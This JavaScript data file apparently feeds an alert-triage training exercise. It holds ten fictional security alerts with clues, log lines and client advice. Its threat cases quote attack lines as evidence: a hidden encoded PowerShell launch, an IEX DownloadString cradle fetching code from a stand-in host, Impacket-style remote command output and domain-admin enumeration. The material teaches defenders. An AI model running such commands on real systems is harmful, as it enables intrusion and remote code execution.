// The ten alerts behind the queue section. Their pictures are in img/queue.
//
// Everything here is made up: people, companies, hosts. Addresses come
// from the ranges reserved for documentation and domains end in .example.
//   threat  the truth, revealed when the card turns over
//   clues   ask = the question on the slip, find = what its other side says, log = the raw evidence, where
//           \u00a0 and \u2060 keep a time, a path or an address in one piece and \u200b is a good place for a new line
//   why     "What gave it away"
//   note    "What I would tell the partner"

export const ALERTS = [
  /* ---------- threats ---------- */
  {
    id: 'rule',
    threat: true,
    from: 'Microsoft 365',
    time: '1:56 PM',
    title: 'A new inbox rule is moving the invoices.',
    text: 'Someone in accounts payable has a new rule in their mailbox. Any message that mentions an invoice or a payment now skips the inbox.',
    clues: [
      {
        ask: 'Where does the mail go?',
        find: 'To RSS Feeds, a folder almost nobody opens. It arrives marked as read, so nothing looks new.',
        log: 'MoveToFolder:\u00a0RSS\u00a0Feeds   MarkAsRead:\u00a0True',
      },
      {
        ask: 'What happened just before?',
        find: 'The same account signed in from a network this user has never used, four minutes earlier.',
        log: '1:52\u00a0PM\u00a0\u00a0UserLoggedIn   203.0.113.77\n1:56\u00a0PM\u00a0\u00a0New-\u2060InboxRule  203.0.113.77',
      },
      {
        ask: 'What is normal for this person?',
        find: 'One office and one phone. In the last 90 days they have not made a single inbox rule.',
      },
    ],
    why: 'A rule that hides invoices might be odd housekeeping, and a new network might be a hotel. Four minutes apart, from the same address, they are one story: somebody wants to read the payment emails first.',
    note: 'Someone other than your user got into this mailbox at 1:52\u00a0PM and set a rule that hides emails about invoices and payments. We recommend resetting the password, signing out every session, deleting the rule and checking the MFA methods on the account. Before anyone pays an invoice this week, please confirm the bank details by phone, on a number you already had.',
  },
  {
    id: 'oauth',
    threat: true,
    from: 'Microsoft 365',
    time: '9:12 AM',
    title: 'Someone let an app read their mail.',
    text: 'One user clicked Accept when an app calling itself Mailbox Backup Helper asked for access to their mailbox. Backing up mail is a normal thing to want.',
    clues: [
      {
        ask: 'What can the app do?',
        find: 'Read every message, and keep reading while the user is away. Changing the password does not remove it.',
        log: 'Mail.Read   offline_access',
      },
      {
        ask: 'Who is behind it?',
        find: 'Nobody that Microsoft could verify. By default only an admin may accept such an app. Here anyone could.',
        log: 'Publisher: unverified\nBlockUserConsent\u200bForRiskyApps: False',
      },
      {
        ask: 'Did IT ask for this?',
        find: 'No. IT already backs up everyone’s mail with another tool, and only this user has the app.',
        log: 'Users with this app: 1\u00a0of\u00a086',
      },
    ],
    why: 'Read access to all mail, for a publisher nobody can verify. Real backup tools are set up by IT, for everyone, under a name you can look up.',
    note: 'One of your users allowed an unknown app to read their whole mailbox. We recommend removing its access and blocking it for the entire company, because a new password will not stop it. Please treat everything in that mailbox as read by someone else, and let IT approve new apps from now on.',
  },
  {
    id: 'word',
    threat: true,
    from: 'Windows laptop',
    time: '10:26 AM',
    title: 'Word just opened PowerShell.',
    text: 'A user opened a document from an email. Two seconds later, Word started PowerShell, the tool administrators use to give commands to Windows.',
    clues: [
      {
        ask: 'How did it start?',
        find: 'In a hidden window, with a command that was encoded so nobody could read it.',
        log: 'winword.exe > powershell.exe\n-w\u00a0hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A...',
      },
      {
        ask: 'What does the command say?',
        find: 'Decoded, it downloads a second script from the internet and runs it straight from memory.',
        log: "IEX (New-\u2060Object Net.WebClient)\n.DownloadString(\u200b'https://cdn.docview.example/a')",
      },
      {
        ask: 'Where does it download from?',
        find: 'A website registered three days ago. No other computer here has ever contacted it.',
        log: 'cdn.docview.example   first\u00a0seen:\u00a0today',
      },
    ],
    why: 'Word writes documents. It has no business starting PowerShell, hiding the window and running code from a website that is three days old.',
    note: 'A document opened at 10:26\u00a0AM ran a hidden command that pulled more code onto this computer. We recommend taking it off the network now, resetting this user’s passwords and finding out who else received the same email. Please keep the email and the document. We need both to see what it was after.',
  },
  {
    id: 'wmi',
    threat: true,
    from: 'Windows server',
    time: '4:07 PM',
    title: 'A server took orders from another computer.',
    text: 'Windows lets one computer run commands on another with nobody sitting in front of it. IT teams do it every day. Someone just did it here.',
    clues: [
      {
        ask: 'What ran on the server?',
        find: 'A command prompt nobody could see. Its answer went to an admin share, in a file named with a timestamp.',
        log: 'wmiprvse.exe > cmd.exe\u00a0/\u2060Q\u00a0/\u2060c\u00a0whoami\n1> \\\\127.0.0.1\\ADMIN$\\\u200b__1796332062.4127338\u00a02>&1',
      },
      {
        ask: 'Which computer gave the order?',
        find: 'A laptop at the front desk, signed in as a server administrator. That pairing has never happened before.',
        log: '4624  Logon\u00a0Type\u00a03  admin.srv  192.0.2.41',
      },
      {
        ask: 'What else did it want to know?',
        find: 'Eleven commands in two minutes: who am I, who are the administrators, which servers are nearby.',
        log: 'net group "Domain\u00a0Admins" /\u2060domain',
      },
    ],
    why: 'Writing each answer to a timestamped file on the server’s own admin share is how Impacket, a toolkit attackers use, reads its results back. An administrator would simply open a session.',
    note: 'Someone is using one of your administrator accounts to run commands on this server from the front desk laptop. We recommend taking both computers off the network now, disabling that account and checking every server it touched today. These are the commands people type when they are looking for the next machine, so speed matters.',
  },
  {
    id: 'remote',
    threat: true,
    from: 'macOS laptop',
    time: '3:38 PM',
    title: 'Somebody installed a remote control tool.',
    text: 'It lets another person see this Mac’s screen and use its mouse and keyboard. Plenty of IT teams depend on one.',
    clues: [
      {
        ask: 'How did it get there?',
        find: 'The user downloaded it in the browser and opened it by hand. IT installs software here remotely.',
        log: '~/Downloads/\u200bSupportSession.pkg   3:38\u00a0PM',
      },
      {
        ask: 'Is it the one they normally use?',
        find: 'No. This partner uses a different tool, and it was already installed and working on this Mac.',
      },
      {
        ask: 'Who can connect through it?',
        find: 'It answers to a relay address that no computer we watch has ever contacted before.',
        log: 'relay.\u200bhelpdesk-\u2060now.example:443   198.51.100.90',
      },
    ],
    why: 'The tool is real software, which is exactly why attackers like it. It came from Downloads, it is not the one this company uses, and it answers to a stranger.',
    note: 'Someone outside your company can see and control this Mac. We recommend taking it off the network, removing the tool and asking the user whether anybody called or emailed about a problem with their computer. Either way, reset every password typed on it since 3:38 PM.',
  },

  /* ---------- fine ---------- */
  {
    id: 'travel',
    threat: false,
    from: 'Microsoft 365',
    time: '8:44 AM',
    title: 'Miami to Dallas in twelve minutes.',
    text: 'One person signed in from Miami and, twelve minutes later, from Dallas. No plane is that fast.',
    clues: [
      {
        ask: 'Whose address is the one in Dallas?',
        find: 'The company’s own. It is where their VPN comes out to the internet, and 40 coworkers used it today.',
        log: '198.51.100.14   VPN\u00a0exit,\u00a0Dallas',
      },
      {
        ask: 'Was it the same device?',
        find: 'Yes. The same company laptop both times, registered and up to date.',
        log: 'LT-\u20600418   Compliant:\u00a0Yes   Managed:\u00a0Yes',
      },
      {
        ask: 'What about the second factor?',
        find: 'Approved in Miami. Dallas reused that session, so nobody was asked again.',
        log: 'MFA requirement satisfied by claim in the\u00a0token',
      },
    ],
    why: 'Nobody traveled: the VPN connected, and the same laptop now reaches the internet through Dallas. The reused MFA alone would not convince me, because a stolen session looks the same.',
    note: 'This was a normal sign-\u2060in. Your user connected to the company VPN, which reaches the internet from Dallas, so it looked like travel. There is nothing to do on your side. We have noted that address as yours, so it will stop raising this alert.',
  },
  {
    id: 'encoded',
    threat: false,
    from: 'Windows, 212 endpoints',
    time: '11:00 AM',
    title: 'The same scrambled command ran on 212 computers.',
    text: 'PowerShell ran a command that was encoded, so nobody can read it at a glance. Attackers do that to hide what they are running.',
    clues: [
      {
        ask: 'What started it?',
        find: 'The partner’s own management agent, the tool their IT team uses to look after every computer.',
        log: 'RmmAgent.exe > powershell.exe\n-enc RwBlAHQALQBIAG8AdABGAGkA...',
      },
      {
        ask: 'What does the command say?',
        find: 'Decoded, it asks Windows which updates are installed. It downloads nothing and changes nothing.',
        log: 'Get-HotFix | Select HotFixID,\u00a0InstalledOn',
      },
      {
        ask: 'Is any computer different?',
        find: 'No. All 212 ran the identical script. A hijacked tool would do that too, so the script is what counts.',
        log: '212\u00a0of\u00a0212   same\u00a0script   11:00\u00a0AM',
      },
    ],
    why: 'Encoding is only a wrapper, so I\u00a0open it. Inside is a harmless question, asked by the tool whose job is to ask it.',
    note: 'This was your own management tool checking which Windows updates are installed on 212 computers. We decoded the script and it only reads information, so there is nothing to do on your side. We will quiet this alert for that exact script only. A different one would still reach us.',
  },
  {
    id: 'task',
    threat: false,
    from: 'Windows laptop',
    time: '2:30 PM',
    title: 'Something scheduled itself to run every hour.',
    text: 'A program created a scheduled task, so Windows will keep starting it even after a restart. Attackers love that. So do ordinary programs.',
    clues: [
      {
        ask: 'Who created it?',
        find: 'The browser’s own updater, signed by the company that makes the browser.',
        log: 'updater.exe   Signature:\u00a0valid',
      },
      {
        ask: 'What does it run?',
        find: 'The same updater, from Program Files, where a normal user cannot place files.',
        log: 'C:\\Program\u00a0Files\\\u200bBrowser\\\u200bUpdate\\\u200bupdater.exe',
      },
      {
        ask: 'Is it the same file everywhere?',
        find: 'Yes. Every computer in the company has this file, identical down to the last byte.',
        log: 'SHA-\u2060256 9f2c7be1...41ab   148\u00a0of\u00a0148',
      },
    ],
    why: 'Where it lives, who signed it and how common it is. Malware that schedules itself usually sits in a user’s folder, unsigned, on one machine.',
    note: 'The scheduled task on this computer belongs to your web browser’s updater. It is signed, it is in the right place and it matches on all 148 of your computers. Please leave it on. An out-\u2060of-\u2060date browser is a far bigger risk than this alert.',
  },
  {
    id: 'lsass',
    threat: false,
    from: 'Windows server',
    time: '6:15 AM',
    title: 'Something read the memory that holds passwords.',
    text: 'Windows keeps sign-\u2060in secrets in a process called LSASS. Attackers read it to steal passwords, so a read like this one raises an alert.',
    clues: [
      {
        ask: 'Which program read it?',
        find: 'The company’s security agent, with a valid signature from the vendor that makes it.',
        log: 'agent.exe > lsass.exe   GrantedAccess\u00a00x1410',
      },
      {
        ask: 'Where else is it installed?',
        find: 'On all 31 of this partner’s servers. Their own IT team put it there.',
        log: 'C:\\Program\u00a0Files\\\u200bEndpointAgent\\   31\u00a0of\u00a031',
      },
      {
        ask: 'What did it do next?',
        find: 'Nothing. It saved no copy of that memory and opened no new connections.',
        log: 'dump\u00a0files:\u00a00   new\u00a0connections:\u00a00',
      },
    ],
    why: 'A security agent checks that memory for tampering, so reading it is part of the job. The signature, the 31 servers and the missing copy all tell the same story.',
    note: 'The program that read sign-\u2060in memory on this server is your own security agent doing its rounds. We checked its signature and confirmed that your team installed it on all 31 servers. There is nothing to do on your side. If this alert ever names a different program, we will be calling you.',
  },
  {
    id: 'rename',
    threat: false,
    from: 'Linux file server',
    time: '5:21 PM',
    title: 'One account renamed 4,000 files in ten minutes.',
    text: 'It happened on a shared drive, one file after another without a pause. Ransomware starts exactly like this. So does tidying up.',
    clues: [
      {
        ask: 'What are the new names?',
        find: 'The old name with 2025 in front. The file type has not changed, so everything still opens.',
        log: 'invoice-\u20600412.pdf > 2025_invoice-\u20600412.pdf',
      },
      {
        ask: 'Can the files still be read?',
        find: 'Yes. Their IT team opened 20, all ordinary documents. Encrypted files look like noise inside.',
        log: '2025_invoice-\u20600412.pdf   starts\u00a0with\u00a0%PDF-\u20601.7',
      },
      {
        ask: 'Who did it, and from where?',
        find: 'Someone in finance, from their usual computer. Nothing new was running on it.',
        log: 'WS-\u2060FINANCE-\u206003   F:\\   new\u00a0programs:\u00a00',
      },
    ],
    why: 'Ransomware scrambles what is inside a file and usually leaves a strange new extension. These kept their contents, their type and a sensible name.',
    note: 'The 4,000 renamed files on your shared drive were someone in finance archiving 2025. Your IT team opened a sample and the contents are intact. There is nothing to do on your side, although a heads-\u2060up before the next big cleanup would save you a phone call from us.',
  },
];
